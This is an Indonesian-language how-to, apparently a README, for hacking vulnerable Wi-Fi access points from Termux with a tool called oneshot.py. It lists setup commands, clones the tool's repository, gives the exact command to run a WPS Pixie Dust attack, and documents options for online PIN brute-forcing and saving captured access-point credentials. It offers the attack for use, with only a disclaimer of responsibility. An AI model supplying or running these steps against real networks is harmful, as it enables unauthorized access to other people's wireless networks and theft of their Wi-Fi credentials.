Hack Pix pada WIFI yang Rentan
Catatan: Saya tidak bertanggung jawab atas kerugian/kerusakan apa pun yang disebabkan oleh tindakan apa pun yang Anda lakukan. DWYOR

'Menginstal Persyaratan'
'pkg update'
'pkg upgrade'
'pkg install git'
'pkg install root-repo'
'pkg install tsu'
'pkg install wget'
'pkg install python-pip'
'pkg install openssl-tool'
'pkg install wpa-supplicant pixiewps iw'
 
openssl

pip install --upgrade pip

pip install wcwidth

Cloning Source 
 
git clone --depth 1 https://github.com/bimz700/Pix.git

Eksekusi 
cd ~/Pix
sudo python3 oneshot.py -i wlan0 --iface-down -K


-------------------------

KALAU MAU COBA YANG LAIN SILAHKAN

-------------------------

Perintah wajib:
-i, --interface=<wlan0> : Nama antarmuka yang akan digunakan

-------------------------

Perintah opsional:
-b, --bssid=<mac> : BSSID dari AP target

-p, --pin=<wps pin> : Gunakan PIN yang ditentukan (string apa saja atau PIN 4/8 digit)

-K, --pixie-dust : Jalankan serangan Pixie Dust

-B, --bruteforce : Jalankan serangan brute-force online

--push-button-connect : Jalankan koneksi tombol tekan (WPS Push Button)

-------------------------

Perintah lanjutan:
-d, --delay=<n> : Atur jeda antara percobaan PIN [0]

-w, --write : Tulis kredensial AP ke berkas jika berhasil

-F, --pixie-force : Jalankan Pixiewps dengan opsi --force (brute-force seluruh rentang)

-X, --show-pixie-cmd : Selalu tampilkan perintah Pixiewps
--vuln-list=<filename> : Gunakan berkas kustom berisi daftar perangkat rentan ['vulnwsc.txt']

--iface-down : Matikan antarmuka jaringan saat pekerjaan selesai

-l, --loop : Jalankan berulang (loop)

-r, --reverse-scan : Balikkan urutan jaringan dalam daftar. Berguna untuk 
layar kecil

--mtk-wifi : Aktifkan driver antarmuka Wi-Fi MediaTek saat startup dan 
non-aktifkan saat keluar
(untuk adapter Wi-Fi internal yang diimplementasikan di SoC MediaTek).
Matikan Wi-Fi di pengaturan sistem sebelum digunakan.

-v, --verbose : Output rinci
Catatan: Gunakan F-Droid Atau GitHub Termux
